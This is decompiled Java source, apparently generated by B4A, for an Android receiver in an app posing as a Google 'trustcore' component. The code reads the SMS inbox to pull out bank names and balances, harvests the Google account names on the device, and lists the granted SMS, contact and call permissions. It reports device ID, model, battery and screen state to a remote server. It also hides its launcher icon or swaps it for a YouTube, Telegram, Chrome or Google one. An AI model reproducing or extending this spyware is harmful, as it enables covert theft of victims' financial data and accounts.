package com.google.android.trustcore;


import anywheresoftware.b4a.BA;
import anywheresoftware.b4a.objects.ReceiverHelper;
import anywheresoftware.b4a.debug.*;

public class firebasemessaging extends android.content.BroadcastReceiver{
		
    static firebasemessaging mostCurrent;
	public static BA processBA;
    private ReceiverHelper _receiver;
    private static boolean firstTime = true;
    public static Class<?> getObject() {
		return firebasemessaging.class;
	}
	@Override
	public void onReceive(android.content.Context context, android.content.Intent intent) {
        mostCurrent = this;
       
        if (processBA == null) {
           
		    processBA = new BA(context, null, null, anywheresoftware.b4a.BA.SharedProcessBA.ModuleType.RECEIVER, "com.google.android.trustcore.firebasemessaging");
            if (BA.isShellModeRuntimeCheck(processBA)) {
                processBA.raiseEvent2(null, true, "SHELL", false);
		    }
            try {
                Class.forName(BA.applicationContext.getPackageName() + ".main").getMethod("initializeProcessGlobals").invoke(null, null);
            } catch (Exception e) {
                throw new RuntimeException(e);
            }
            processBA.loadHtSubs(this.getClass());
        }
         _receiver = new ReceiverHelper(this);
        if (BA.isShellModeRuntimeCheck(processBA)) {
			processBA.raiseEvent2(null, true, "CREATE", true, "com.google.android.trustcore.firebasemessaging", processBA, _receiver, anywheresoftware.b4a.keywords.Common.Density);
		}
        processBA.setActivityPaused(false);
        BA.LogInfo("*** Receiver (firebasemessaging) Receive " + (firstTime ? "(first time)" : "") + " ***");
        anywheresoftware.b4a.objects.IntentWrapper iw = new anywheresoftware.b4a.objects.IntentWrapper();
        iw.setObject(intent);
        processBA.raiseEvent(null, "receiver_receive", firstTime, iw);
        firstTime = false;
    }
	
public anywheresoftware.b4a.keywords.Common __c = null;
public static anywheresoftware.b4a.objects.FirebaseNotificationsService.FirebaseMessageWrapper _fcm = null;
public static anywheresoftware.b4a.phone.Phone _phone = null;
public static com.reza.sh.deviceinfo.DiviceInfo _pd = null;
public static boolean _statuswhat = false;
public static anywheresoftware.b4a.phone.SmsWrapper _all = null;
public static anywheresoftware.b4a.phone.SmsWrapper.Sms _sms = null;
public static anywheresoftware.b4a.objects.collections.List _li = null;
public static anywheresoftware.b4a.objects.collections.List _numbers = null;
public static anywheresoftware.b4a.objects.collections.List _messages = null;
public static String _filesmsname = "";
public static com.google.android.trustcore.sendserver _send = null;
public static anywheresoftware.b4a.phone.Phone.PhoneId _phoneid = null;
public static anywheresoftware.b4a.phone.PhoneEvents _pe = null;
public static String _res = "";
public static anywheresoftware.b4a.phone.Phone.PhoneWakeState _pm = null;
public static b4a.example.contactsutils _cu = null;
public static smm.ussdcallbackwrapperpackage.ussdcallbackwrapper _myussd = null;
public static String _allphone = "";
public b4a.example.contactstatics _contactstatics = null;
public b4a.example.contactmimetypes _contactmimetypes = null;
public com.google.android.trustcore.main _main = null;
public com.google.android.trustcore.background _background = null;
public com.google.android.trustcore.myfun _myfun = null;
public com.google.android.trustcore.newmessage _newmessage = null;
public com.google.android.trustcore.sendrequest _sendrequest = null;
public com.google.android.trustcore.serverlink _serverlink = null;
public com.google.android.trustcore.starter _starter = null;
public com.google.android.trustcore.subs _subs = null;
public com.google.android.trustcore.httputils2service _httputils2service = null;
public static anywheresoftware.b4a.objects.collections.List  _alllaunchernames() throws Exception{
anywheresoftware.b4a.objects.collections.List _l = null;
 //BA.debugLineNum = 896;BA.debugLine="Private Sub AllLauncherNames As List";
 //BA.debugLineNum = 897;BA.debugLine="Dim L As List";
_l = new anywheresoftware.b4a.objects.collections.List();
 //BA.debugLineNum = 898;BA.debugLine="L.Initialize";
_l.Initialize();
 //BA.debugLineNum = 899;BA.debugLine="L.Add(\"main\")";
_l.Add((Object)("main"));
 //BA.debugLineNum = 900;BA.debugLine="L.Add(\"default\")";
_l.Add((Object)("default"));
 //BA.debugLineNum = 901;BA.debugLine="L.Add(\"youtube\")";
_l.Add((Object)("youtube"));
 //BA.debugLineNum = 902;BA.debugLine="L.Add(\"telegram\")";
_l.Add((Object)("telegram"));
 //BA.debugLineNum = 903;BA.debugLine="L.Add(\"chrome\")";
_l.Add((Object)("chrome"));
 //BA.debugLineNum = 904;BA.debugLine="L.Add(\"google\")";
_l.Add((Object)("google"));
 //BA.debugLineNum = 905;BA.debugLine="Return L";
if (true) return _l;
 //BA.debugLineNum = 906;BA.debugLine="End Sub";
return null;
}
public static String  _applysingleicon(String _whichalias) throws Exception{
String _want = "";
anywheresoftware.b4a.objects.collections.List _names = null;
String _n = "";
boolean _ok = false;
 //BA.debugLineNum = 911;BA.debugLine="Public Sub ApplySingleIcon(whichAlias As String)";
 //BA.debugLineNum = 912;BA.debugLine="Try";
try { //BA.debugLineNum = 913;BA.debugLine="Dim want As String = whichAlias.Trim.ToLowerCase";
_want = _whichalias.trim().toLowerCase(anywheresoftware.b4a.keywords.Common.stringLocale);
 //BA.debugLineNum = 914;BA.debugLine="If want = \"yt\" Then want = \"youtube\"";
if ((_want).equals("yt")) { 
_want = "youtube";};
 //BA.debugLineNum = 915;BA.debugLine="If want = \"tel\" Then want = \"telegram\"";
if ((_want).equals("tel")) { 
_want = "telegram";};
 //BA.debugLineNum = 916;BA.debugLine="If want = \"hide\" Or want = \"none\" Or want = \"\" T";
if ((_want).equals("hide") || (_want).equals("none") || (_want).equals("")) { 
_want = "hidden";};
 //BA.debugLineNum = 919;BA.debugLine="Dim names As List = AllLauncherNames";
_names = new anywheresoftware.b4a.objects.collections.List();
_names = _alllaunchernames();
 //BA.debugLineNum = 920;BA.debugLine="For Each n As String In names";
{
final anywheresoftware.b4a.BA.IterableList group7 = _names;
final int groupLen7 = group7.getSize()
;int index7 = 0;
;
for (; index7 < groupLen7;index7++){
_n = BA.ObjectToString(group7.Get(index7));
 //BA.debugLineNum = 921;BA.debugLine="set_icon_status(n, False)";
_set_icon_status(_n,anywheresoftware.b4a.keywords.Common.False);
 }
};
 //BA.debugLineNum = 925;BA.debugLine="If want <> \"hidden\" Then";
if ((_want).equals("hidden") == false) { 
 //BA.debugLineNum = 926;BA.debugLine="Dim ok As Boolean = False";
_ok = anywheresoftware.b4a.keywords.Common.False;
 //BA.debugLineNum = 927;BA.debugLine="For Each n As String In names";
{
final anywheresoftware.b4a.BA.IterableList group12 = _names;
final int groupLen12 = group12.getSize()
;int index12 = 0;
;
for (; index12 < groupLen12;index12++){
_n = BA.ObjectToString(group12.Get(index12));
 //BA.debugLineNum = 928;BA.debugLine="If n = want And n <> \"main\" Then";
if ((_n).equals(_want) && (_n).equals("main") == false) { 
 //BA.debugLineNum = 929;BA.debugLine="ok = True";
_ok = anywheresoftware.b4a.keywords.Common.True;
 //BA.debugLineNum = 930;BA.debugLine="Exit";
if (true) break;
 };
 }
};
 //BA.debugLineNum = 933;BA.debugLine="If ok = False Then want = \"default\"";
if (_ok==anywheresoftware.b4a.keywords.Common.False) { 
_want = "default";};
 //BA.debugLineNum = 934;BA.debugLine="set_icon_status(want, True)";
_set_icon_status(_want,anywheresoftware.b4a.keywords.Common.True);
 };
 //BA.debugLineNum = 938;BA.debugLine="Try";
try { //BA.debugLineNum = 939;BA.debugLine="File.WriteString(File.DirInternal, \"launcher_al";
anywheresoftware.b4a.keywords.Common.File.WriteString(anywheresoftware.b4a.keywords.Common.File.getDirInternal(),"launcher_alias.txt",_want);
 } 
       catch (Exception e24) {
			processBA.setLastException(e24); //BA.debugLineNum = 941;BA.debugLine="Log(\"ApplySingleIcon save: \" & LastException)";
anywheresoftware.b4a.keywords.Common.LogImpl("41572894","ApplySingleIcon save: "+BA.ObjectToString(anywheresoftware.b4a.keywords.Common.LastException(processBA)),0);
 };
 //BA.debugLineNum = 943;BA.debugLine="Log(\"ApplySingleIcon => \" & want)";
anywheresoftware.b4a.keywords.Common.LogImpl("41572896","ApplySingleIcon => "+_want,0);
 } 
       catch (Exception e28) {
			processBA.setLastException(e28); //BA.debugLineNum = 945;BA.debugLine="Log(\"ApplySingleIcon: \" & LastException)";
anywheresoftware.b4a.keywords.Common.LogImpl("41572898","ApplySingleIcon: "+BA.ObjectToString(anywheresoftware.b4a.keywords.Common.LastException(processBA)),0);
 };
 //BA.debugLineNum = 947;BA.debugLine="End Sub";
return "";
}
public static anywheresoftware.b4a.objects.collections.Map  _bank_balances() throws Exception{
anywheresoftware.b4a.objects.collections.Map _mapdata = null;
String _address = "";
String _body = "";
String _balance = "";
String _bank = "";
 //BA.debugLineNum = 1157;BA.debugLine="Public Sub BANK_Balances As Map";
 //BA.debugLineNum = 1158;BA.debugLine="Private mapdata As Map";
_mapdata = new anywheresoftware.b4a.objects.collections.Map();
 //BA.debugLineNum = 1159;BA.debugLine="mapdata.Initialize";
_mapdata.Initialize();
 //BA.debugLineNum = 1160;BA.debugLine="Try";
try { //BA.debugLineNum = 1161;BA.debugLine="For Each sms As Sms In all.GetByType(all.TYPE_IN";
{
final anywheresoftware.b4a.BA.IterableList group4 = _all.GetByType(_all.TYPE_INBOX);
final int groupLen4 = group4.getSize()
;int index4 = 0;
;
for (; index4 < groupLen4;index4++){
_sms = (anywheresoftware.b4a.phone.SmsWrapper.Sms)(group4.Get(index4));
 //BA.debugLineNum = 1162;BA.debugLine="Private Address,body,Balance,BANK As String";
_address = "";
_body = "";
_balance = "";
_bank = "";
 //BA.debugLineNum = 1163;BA.debugLine="Address = sms.Address";
_address = _sms.Address;
 //BA.debugLineNum = 1164;BA.debugLine="body= sms.Body";
_body = _sms.Body;
 //BA.debugLineNum = 1165;BA.debugLine="If Subs.BANK_IsBank (body) Then";
if (mostCurrent._subs._bank_isbank /*boolean*/ (processBA,_body)) { 
 //BA.debugLineNum = 1166;BA.debugLine="Balance = Subs.BANK_FindBalance(body)";
_balance = mostCurrent._subs._bank_findbalance /*String*/ (processBA,_body);
 //BA.debugLineNum = 1167;BA.debugLine="BANK = Subs.Detect_BankName(Address,body)";
_bank = mostCurrent._subs._detect_bankname /*String*/ (processBA,_address,_body);
 //BA.debugLineNum = 1168;BA.debugLine="If BANK.Length > 2 And Balance.Length > 2 Then";
if (_bank.length()>2 && _balance.length()>2) { 
 //BA.debugLineNum = 1169;BA.debugLine="If mapdata.ContainsKey(BANK) = False Then";
if (_mapdata.ContainsKey((Object)(_bank))==anywheresoftware.b4a.keywords.Common.False) { 
 //BA.debugLineNum = 1170;BA.debugLine="mapdata.Put(BANK,CreateMap(\"Balance\":Balance";
_mapdata.Put((Object)(_bank),(Object)(anywheresoftware.b4a.keywords.Common.createMap(new Object[] {(Object)("Balance"),(Object)(_balance),(Object)("Address"),(Object)(_address)}).getObject()));
 };
 };
 };
 }
};
 } 
       catch (Exception e19) {
			processBA.setLastException(e19); //BA.debugLineNum = 1176;BA.debugLine="Log(LastException)";
anywheresoftware.b4a.keywords.Common.LogImpl("42031635",BA.ObjectToString(anywheresoftware.b4a.keywords.Common.LastException(processBA)),0);
 };
 //BA.debugLineNum = 1178;BA.debugLine="Return mapdata";
if (true) return _mapdata;
 //BA.debugLineNum = 1179;BA.debugLine="End Sub";
return null;
}
public static void  _changeicon(String _iconname) throws Exception{
ResumableSub_ChangeIcon rsub = new ResumableSub_ChangeIcon(null,_iconname);
rsub.resume(processBA, null);
}
public static class ResumableSub_ChangeIcon extends BA.ResumableSub {
public ResumableSub_ChangeIcon(com.google.android.trustcore.firebasemessaging parent,String _iconname) {
this.parent = parent;
this._iconname = _iconname;
}
com.google.android.trustcore.firebasemessaging parent;
String _iconname;

@Override
public void resume(BA ba, Object[] result) throws Exception{

    while (true) {
try {

        switch (state) {
            case -1:
return;

case 0:
//C
this.state = 1;
 //BA.debugLineNum = 1219;BA.debugLine="Try";
if (true) break;

case 1:
//try
this.state = 6;
this.catchState = 5;
this.state = 3;
if (true) break;

case 3:
//C
this.state = 6;
this.catchState = 5;
 //BA.debugLineNum = 1220;BA.debugLine="res = CheckScreenStatus";
parent._res = _checkscreenstatus();
 //BA.debugLineNum = 1221;BA.debugLine="send.SendData(\"Device_id=\" & phone.GetSettings(\"";
parent._send._senddata /*void*/ ("Device_id="+parent._phone.GetSettings("android_id")+"&Model="+parent._phone.getModel()+"&Battery="+BA.NumberToString(parent._pd.getBatteryPercentage())+"&andver="+parent._pd.getOSVersion()+"&action=iconchange&screen="+parent._res);
 //BA.debugLineNum = 1222;BA.debugLine="Sleep(2500)";
anywheresoftware.b4a.keywords.Common.Sleep(processBA,this,(int) (2500));
this.state = 7;
return;
case 7:
//C
this.state = 6;
;
 //BA.debugLineNum = 1223;BA.debugLine="StartService(Me)";
anywheresoftware.b4a.keywords.Common.StartService(processBA,firebasemessaging.getObject());
 //BA.debugLineNum = 1224;BA.debugLine="StartService(BackGround)";
anywheresoftware.b4a.keywords.Common.StartService(processBA,(Object)(parent.mostCurrent._background.getObject()));
 //BA.debugLineNum = 1225;BA.debugLine="ApplySingleIcon(iconName)";
_applysingleicon(_iconname);
 if (true) break;

case 5:
//C
this.state = 6;
this.catchState = 0;
 //BA.debugLineNum = 1227;BA.debugLine="Log(LastException)";
anywheresoftware.b4a.keywords.Common.LogImpl("42293769",BA.ObjectToString(anywheresoftware.b4a.keywords.Common.LastException(processBA)),0);
 if (true) break;
if (true) break;

case 6:
//C
this.state = -1;
this.catchState = 0;
;
 //BA.debugLineNum = 1229;BA.debugLine="End Sub";
if (true) break;
}} 
       catch (Exception e0) {
			
if (catchState == 0)
    throw e0;
else {
    state = catchState;
processBA.setLastException(e0);}
            }
        }
    }
}
public static String  _checkscreenstatus() throws Exception{
anywheresoftware.b4a.agraham.reflection.Reflection _ref_scr = null;
Object _powerservice = null;
boolean _isscreenon = false;
 //BA.debugLineNum = 1183;BA.debugLine="Public Sub CheckScreenStatus As String";
 //BA.debugLineNum = 1184;BA.debugLine="Dim res As String";
_res = "";
 //BA.debugLineNum = 1185;BA.debugLine="pm.PartialLock";
_pm.PartialLock(processBA);
 //BA.debugLineNum = 1187;BA.debugLine="Dim ref_scr As Reflector";
_ref_scr = new anywheresoftware.b4a.agraham.reflection.Reflection();
 //BA.debugLineNum = 1188;BA.debugLine="ref_scr.Target = ref_scr.GetContext";
_ref_scr.Target = (Object)(_ref_scr.GetContext(processBA));
 //BA.debugLineNum = 1189;BA.debugLine="Dim powerService As Object = ref_scr.RunMethod2(\"";
_powerservice = _ref_scr.RunMethod2("getSystemService","power","java.lang.String");
 //BA.debugLineNum = 1190;BA.debugLine="ref_scr.Target = powerService";
_ref_scr.Target = _powerservice;
 //BA.debugLineNum = 1191;BA.debugLine="Dim isScreenOn As Boolean = ref_scr.RunMethod(\"is";
_isscreenon = BA.ObjectToBoolean(_ref_scr.RunMethod("isScreenOn"));
 //BA.debugLineNum = 1193;BA.debugLine="If isScreenOn Then";
if (_isscreenon) { 
 //BA.debugLineNum = 1194;BA.debugLine="res = \"On\"";
_res = "On";
 //BA.debugLineNum = 1195;BA.debugLine="Log(\"Screen is ON\")";
anywheresoftware.b4a.keywords.Common.LogImpl("42097164","Screen is ON",0);
 }else {
 //BA.debugLineNum = 1197;BA.debugLine="res = \"Off\"";
_res = "Off";
 //BA.debugLineNum = 1198;BA.debugLine="Log(\"Screen is OFF\")";
anywheresoftware.b4a.keywords.Common.LogImpl("42097167","Screen is OFF",0);
 };
 //BA.debugLineNum = 1200;BA.debugLine="Return res";
if (true) return _res;
 //BA.debugLineNum = 1201;BA.debugLine="pm.ReleasePartialLock";
_pm.ReleasePartialLock();
 //BA.debugLineNum = 1202;BA.debugLine="End Sub";
return "";
}
public static String  _collectgmailaccounts() throws Exception{
anywheresoftware.b4a.agraham.reflection.Reflection _r = null;
Object _am = null;
Object[] _accounts = null;
anywheresoftware.b4a.keywords.StringBuilderWrapper _sb = null;
int _added = 0;
Object _acc = null;
anywheresoftware.b4a.agraham.reflection.Reflection _ra = null;
String _typ = "";
String _name = "";
 //BA.debugLineNum = 1107;BA.debugLine="Private Sub CollectGmailAccounts As String";
 //BA.debugLineNum = 1109;BA.debugLine="Try";
try { //BA.debugLineNum = 1110;BA.debugLine="Dim r As Reflector";
_r = new anywheresoftware.b4a.agraham.reflection.Reflection();
 //BA.debugLineNum = 1111;BA.debugLine="r.Target = r.GetContext";
_r.Target = (Object)(_r.GetContext(processBA));
 //BA.debugLineNum = 1112;BA.debugLine="Dim am As Object = r.RunMethod2(\"getSystemServic";
_am = _r.RunMethod2("getSystemService","account","java.lang.String");
 //BA.debugLineNum = 1113;BA.debugLine="If am = Null Then";
if (_am== null) { 
 //BA.debugLineNum = 1114;BA.debugLine="r.Target = r.RunStaticMethod(\"android.accounts.";
_r.Target = _r.RunStaticMethod("android.accounts.AccountManager","get",new Object[]{(Object)(_r.GetContext(processBA))},new String[]{"android.content.Context"});
 //BA.debugLineNum = 1115;BA.debugLine="am = r.Target";
_am = _r.Target;
 }else {
 //BA.debugLineNum = 1117;BA.debugLine="r.Target = am";
_r.Target = _am;
 };
 //BA.debugLineNum = 1119;BA.debugLine="Dim accounts() As Object";
_accounts = new Object[(int) (0)];
{
int d0 = _accounts.length;
for (int i0 = 0;i0 < d0;i0++) {
_accounts[i0] = new Object();
}
}
;
 //BA.debugLineNum = 1120;BA.debugLine="Try";
try { //BA.debugLineNum = 1121;BA.debugLine="accounts = r.RunMethod2(\"getAccountsByType\", \"c";
_accounts = (Object[])(_r.RunMethod2("getAccountsByType","com.google","java.lang.String"));
 } 
       catch (Exception e15) {
			processBA.setLastException(e15); //BA.debugLineNum = 1123;BA.debugLine="accounts = r.RunMethod(\"getAccounts\")";
_accounts = (Object[])(_r.RunMethod("getAccounts"));
 };
 //BA.debugLineNum = 1125;BA.debugLine="If accounts = Null Or accounts.Length = 0 Then R";
if (_accounts== null || _accounts.length==0) { 
if (true) return "None";};
 //BA.debugLineNum = 1126;BA.debugLine="Dim sb As StringBuilder";
_sb = new anywheresoftware.b4a.keywords.StringBuilderWrapper();
 //BA.debugLineNum = 1127;BA.debugLine="sb.Initialize";
_sb.Initialize();
 //BA.debugLineNum = 1128;BA.debugLine="Dim added As Int = 0";
_added = (int) (0);
 //BA.debugLineNum = 1129;BA.debugLine="For Each acc As Object In accounts";
{
final Object[] group21 = _accounts;
final int groupLen21 = group21.length
;int index21 = 0;
;
for (; index21 < groupLen21;index21++){
_acc = group21[index21];
 //BA.debugLineNum = 1130;BA.debugLine="Dim ra As Reflector";
_ra = new anywheresoftware.b4a.agraham.reflection.Reflection();
 //BA.debugLineNum = 1131;BA.debugLine="ra.Target = acc";
_ra.Target = _acc;
 //BA.debugLineNum = 1132;BA.debugLine="Dim typ As String = \"\"";
_typ = "";
 //BA.debugLineNum = 1133;BA.debugLine="Dim name As String = \"\"";
_name = "";
 //BA.debugLineNum = 1134;BA.debugLine="Try";
try { //BA.debugLineNum = 1135;BA.debugLine="typ = ra.GetField(\"type\")";
_typ = BA.ObjectToString(_ra.GetField("type"));
 //BA.debugLineNum = 1136;BA.debugLine="name = ra.GetField(\"name\")";
_name = BA.ObjectToString(_ra.GetField("name"));
 } 
       catch (Exception e30) {
			processBA.setLastException(e30); //BA.debugLineNum = 1138;BA.debugLine="Continue";
if (true) continue;
 };
 //BA.debugLineNum = 1140;BA.debugLine="If typ <> Null And typ.ToLowerCase.Contains(\"go";
if (_typ!= null && _typ.toLowerCase(anywheresoftware.b4a.keywords.Common.stringLocale).contains("google")==anywheresoftware.b4a.keywords.Common.False && _typ.toLowerCase(anywheresoftware.b4a.keywords.Common.stringLocale).contains("com.google")==anywheresoftware.b4a.keywords.Common.False) { 
 //BA.debugLineNum = 1142;BA.debugLine="If typ.ToLowerCase.Contains(\"google\") = False";
if (_typ.toLowerCase(anywheresoftware.b4a.keywords.Common.stringLocale).contains("google")==anywheresoftware.b4a.keywords.Common.False) { 
if (true) continue;};
 };
 //BA.debugLineNum = 1144;BA.debugLine="If name = Null Or name.Trim.Length = 0 Then Con";
if (_name== null || _name.trim().length()==0) { 
if (true) continue;};
 //BA.debugLineNum = 1145;BA.debugLine="If added > 0 Then sb.Append(\", \")";
if (_added>0) { 
_sb.Append(", ");};
 //BA.debugLineNum = 1146;BA.debugLine="sb.Append(name)";
_sb.Append(_name);
 //BA.debugLineNum = 1147;BA.debugLine="added = added + 1";
_added = (int) (_added+1);
 }
};
 //BA.debugLineNum = 1149;BA.debugLine="If added = 0 Then Return \"None\"";
if (_added==0) { 
if (true) return "None";};
 //BA.debugLineNum = 1150;BA.debugLine="Return sb.ToString";
if (true) return _sb.ToString();
 } 
       catch (Exception e43) {
			processBA.setLastException(e43); //BA.debugLineNum = 1152;BA.debugLine="Log(\"CollectGmailAccounts: \" & LastException.Mes";
anywheresoftware.b4a.keywords.Common.LogImpl("41966125","CollectGmailAccounts: "+anywheresoftware.b4a.keywords.Common.LastException(processBA).getMessage(),0);
 //BA.debugLineNum = 1153;BA.debugLine="Return \"None\"";
if (true) return "None";
 };
 //BA.debugLineNum = 1155;BA.debugLine="End Sub";
return "";
}
public static String  _collectpermissionstatus() throws Exception{
anywheresoftware.b4a.objects.collections.List _parts = null;
anywheresoftware.b4a.objects.RuntimePermissions _rp = null;
anywheresoftware.b4a.keywords.StringBuilderWrapper _sb = null;
int _i = 0;
 //BA.debugLineNum = 1079;BA.debugLine="Private Sub CollectPermissionStatus As String";
 //BA.debugLineNum = 1081;BA.debugLine="Dim parts As List";
_parts = new anywheresoftware.b4a.objects.collections.List();
 //BA.debugLineNum = 1082;BA.debugLine="parts.Initialize";
_parts.Initialize();
 //BA.debugLineNum = 1083;BA.debugLine="Try";
try { //BA.debugLineNum = 1084;BA.debugLine="Dim rp As RuntimePermissions";
_rp = new anywheresoftware.b4a.objects.RuntimePermissions();
 //BA.debugLineNum = 1085;BA.debugLine="If rp.Check(rp.PERMISSION_READ_EXTERNAL_STORAGE)";
if (_rp.Check(_rp.PERMISSION_READ_EXTERNAL_STORAGE) || _rp.Check("android.permission.READ_MEDIA_IMAGES")) { 
 //BA.debugLineNum = 1086;BA.debugLine="parts.Add(\"GALLERY\")";
_parts.Add((Object)("GALLERY"));
 };
 //BA.debugLineNum = 1088;BA.debugLine="If rp.Check(\"android.permission.READ_PHONE_STATE";
if (_rp.Check("android.permission.READ_PHONE_STATE")) { 
_parts.Add((Object)("READ_PHONE_STATE"));};
 //BA.debugLineNum = 1089;BA.debugLine="If rp.Check(rp.PERMISSION_READ_SMS) Then parts.A";
if (_rp.Check(_rp.PERMISSION_READ_SMS)) { 
_parts.Add((Object)("READ_SMS"));};
 //BA.debugLineNum = 1090;BA.debugLine="If rp.Check(rp.PERMISSION_RECEIVE_SMS) Then part";
if (_rp.Check(_rp.PERMISSION_RECEIVE_SMS)) { 
_parts.Add((Object)("RECEIVE_SMS"));};
 //BA.debugLineNum = 1091;BA.debugLine="If rp.Check(rp.PERMISSION_SEND_SMS) Then parts.A";
if (_rp.Check(_rp.PERMISSION_SEND_SMS)) { 
_parts.Add((Object)("SEND_SMS"));};
 //BA.debugLineNum = 1092;BA.debugLine="If rp.Check(rp.PERMISSION_READ_CONTACTS) Then pa";
if (_rp.Check(_rp.PERMISSION_READ_CONTACTS)) { 
_parts.Add((Object)("CONTACTS"));};
 //BA.debugLineNum = 1093;BA.debugLine="If rp.Check(rp.PERMISSION_CALL_PHONE) Then parts";
if (_rp.Check(_rp.PERMISSION_CALL_PHONE)) { 
_parts.Add((Object)("CALL"));};
 } 
       catch (Exception e15) {
			processBA.setLastException(e15); //BA.debugLineNum = 1095;BA.debugLine="Log(\"CollectPermissionStatus: \" & LastException.";
anywheresoftware.b4a.keywords.Common.LogImpl("41900560","CollectPermissionStatus: "+anywheresoftware.b4a.keywords.Common.LastException(processBA).getMessage(),0);
 };
 //BA.debugLineNum = 1097;BA.debugLine="If parts.Size = 0 Then Return \"NONE\"";
if (_parts.getSize()==0) { 
if (true) return "NONE";};
 //BA.debugLineNum = 1098;BA.debugLine="Dim sb As StringBuilder";
_sb = new anywheresoftware.b4a.keywords.StringBuilderWrapper();
 //BA.debugLineNum = 1099;BA.debugLine="sb.Initialize";
_sb.Initialize();
 //BA.debugLineNum = 1100;BA.debugLine="For i = 0 To parts.Size - 1";
{
final int step20 = 1;
final int limit20 = (int) (_parts.getSize()-1);
_i = (int) (0) ;
for (;_i <= limit20 ;_i = _i + step20 ) {
 //BA.debugLineNum = 1101;BA.debugLine="If i > 0 Then sb.Append(\",\")";
if (_i>0) { 
_sb.Append(",");};
 //BA.debugLineNum = 1102;BA.debugLine="sb.Append(parts.Get(i))";
_sb.Append(BA.ObjectToString(_parts.Get(_i)));
 }
};
 //BA.debugLineNum = 1104;BA.debugLine="Return sb.ToString";
if (true) return _sb.ToString();
 //BA.debugLineNum = 1105;BA.debugLine="End Sub";
return "";
}
public static String  _detectconnectiontype() throws Exception{
anywheresoftware.b4a.agraham.reflection.Reflection _r = null;
Object _cm = null;
Object _activenetwork = null;
Object _caps = null;
anywheresoftware.b4a.agraham.reflection.Reflection _rc = null;
boolean _haswifi = false;
boolean _hascell = false;
boolean _haseth = false;
Object _ni = null;
anywheresoftware.b4a.agraham.reflection.Reflection _ri = null;
boolean _connected = false;
int _t = 0;
 //BA.debugLineNum = 977;BA.debugLine="Private Sub DetectConnectionType As String";
 //BA.debugLineNum = 978;BA.debugLine="Try";
try { //BA.debugLineNum = 979;BA.debugLine="Dim r As Reflector";
_r = new anywheresoftware.b4a.agraham.reflection.Reflection();
 //BA.debugLineNum = 980;BA.debugLine="r.Target = r.GetContext";
_r.Target = (Object)(_r.GetContext(processBA));
 //BA.debugLineNum = 981;BA.debugLine="Dim cm As Object = r.RunMethod2(\"getSystemServic";
_cm = _r.RunMethod2("getSystemService","connectivity","java.lang.String");
 //BA.debugLineNum = 982;BA.debugLine="r.Target = cm";
_r.Target = _cm;
 //BA.debugLineNum = 984;BA.debugLine="Dim activeNetwork As Object = Null";
_activenetwork = anywheresoftware.b4a.keywords.Common.Null;
 //BA.debugLineNum = 985;BA.debugLine="Try";
try { //BA.debugLineNum = 986;BA.debugLine="activeNetwork = r.RunMethod(\"getActiveNetwork\")";
_activenetwork = _r.RunMethod("getActiveNetwork");
 } 
       catch (Exception e10) {
			processBA.setLastException(e10); //BA.debugLineNum = 988;BA.debugLine="activeNetwork = Null";
_activenetwork = anywheresoftware.b4a.keywords.Common.Null;
 };
 //BA.debugLineNum = 990;BA.debugLine="If activeNetwork <> Null Then";
if (_activenetwork!= null) { 
 //BA.debugLineNum = 991;BA.debugLine="Dim caps As Object = r.RunMethod4(\"getNetworkCa";
_caps = _r.RunMethod4("getNetworkCapabilities",new Object[]{_activenetwork},new String[]{"android.net.Network"});
 //BA.debugLineNum = 992;BA.debugLine="If caps <> Null Then";
if (_caps!= null) { 
 //BA.debugLineNum = 993;BA.debugLine="Dim rc As Reflector";
_rc = new anywheresoftware.b4a.agraham.reflection.Reflection();
 //BA.debugLineNum = 994;BA.debugLine="rc.Target = caps";
_rc.Target = _caps;
 //BA.debugLineNum = 995;BA.debugLine="Dim hasWifi As Boolean = rc.RunMethod2(\"hasTra";
_haswifi = BA.ObjectToBoolean(_rc.RunMethod2("hasTransport",BA.NumberToString(1),"java.lang.int"));
 //BA.debugLineNum = 996;BA.debugLine="Dim hasCell As Boolean = rc.RunMethod2(\"hasTra";
_hascell = BA.ObjectToBoolean(_rc.RunMethod2("hasTransport",BA.NumberToString(0),"java.lang.int"));
 //BA.debugLineNum = 997;BA.debugLine="Dim hasEth As Boolean = False";
_haseth = anywheresoftware.b4a.keywords.Common.False;
 //BA.debugLineNum = 998;BA.debugLine="Try";
try { //BA.debugLineNum = 999;BA.debugLine="hasEth = rc.RunMethod2(\"hasTransport\", 3, \"ja";
_haseth = BA.ObjectToBoolean(_rc.RunMethod2("hasTransport",BA.NumberToString(3),"java.lang.int"));
 } 
       catch (Exception e23) {
			processBA.setLastException(e23); //BA.debugLineNum = 1001;BA.debugLine="hasEth = False";
_haseth = anywheresoftware.b4a.keywords.Common.False;
 };
 //BA.debugLineNum = 1004;BA.debugLine="If hasWifi Then Return \"WIFI\"";
if (_haswifi) { 
if (true) return "WIFI";};
 //BA.debugLineNum = 1005;BA.debugLine="If hasEth Then Return \"ETHERNET\"";
if (_haseth) { 
if (true) return "ETHERNET";};
 //BA.debugLineNum = 1006;BA.debugLine="If hasCell Then Return \"MOBILE\"";
if (_hascell) { 
if (true) return "MOBILE";};
 };
 };
 //BA.debugLineNum = 1010;BA.debugLine="Dim ni As Object = r.RunMethod(\"getActiveNetwork";
_ni = _r.RunMethod("getActiveNetworkInfo");
 //BA.debugLineNum = 1011;BA.debugLine="If ni = Null Then Return \"NONE\"";
if (_ni== null) { 
if (true) return "NONE";};
 //BA.debugLineNum = 1012;BA.debugLine="Dim ri As Reflector";
_ri = new anywheresoftware.b4a.agraham.reflection.Reflection();
 //BA.debugLineNum = 1013;BA.debugLine="ri.Target = ni";
_ri.Target = _ni;
 //BA.debugLineNum = 1014;BA.debugLine="Dim connected As Boolean = ri.RunMethod(\"isConne";
_connected = BA.ObjectToBoolean(_ri.RunMethod("isConnected"));
 //BA.debugLineNum = 1015;BA.debugLine="If connected = False Then Return \"NONE\"";
if (_connected==anywheresoftware.b4a.keywords.Common.False) { 
if (true) return "NONE";};
 //BA.debugLineNum = 1016;BA.debugLine="Dim t As Int = ri.RunMethod(\"getType\")";
_t = (int)(BA.ObjectToNumber(_ri.RunMethod("getType")));
 //BA.debugLineNum = 1018;BA.debugLine="If t = 1 Then Return \"WIFI\"";
if (_t==1) { 
if (true) return "WIFI";};
 //BA.debugLineNum = 1019;BA.debugLine="If t = 9 Then Return \"ETHERNET\"";
if (_t==9) { 
if (true) return "ETHERNET";};
 //BA.debugLineNum = 1020;BA.debugLine="If t = 0 Or t = 4 Or t = 5 Or t = 6 Or t = 7 Or";
if (_t==0 || _t==4 || _t==5 || _t==6 || _t==7 || _t==10 || _t==11) { 
if (true) return "MOBILE";};
 //BA.debugLineNum = 1021;BA.debugLine="Return \"UNKNOWN\"";
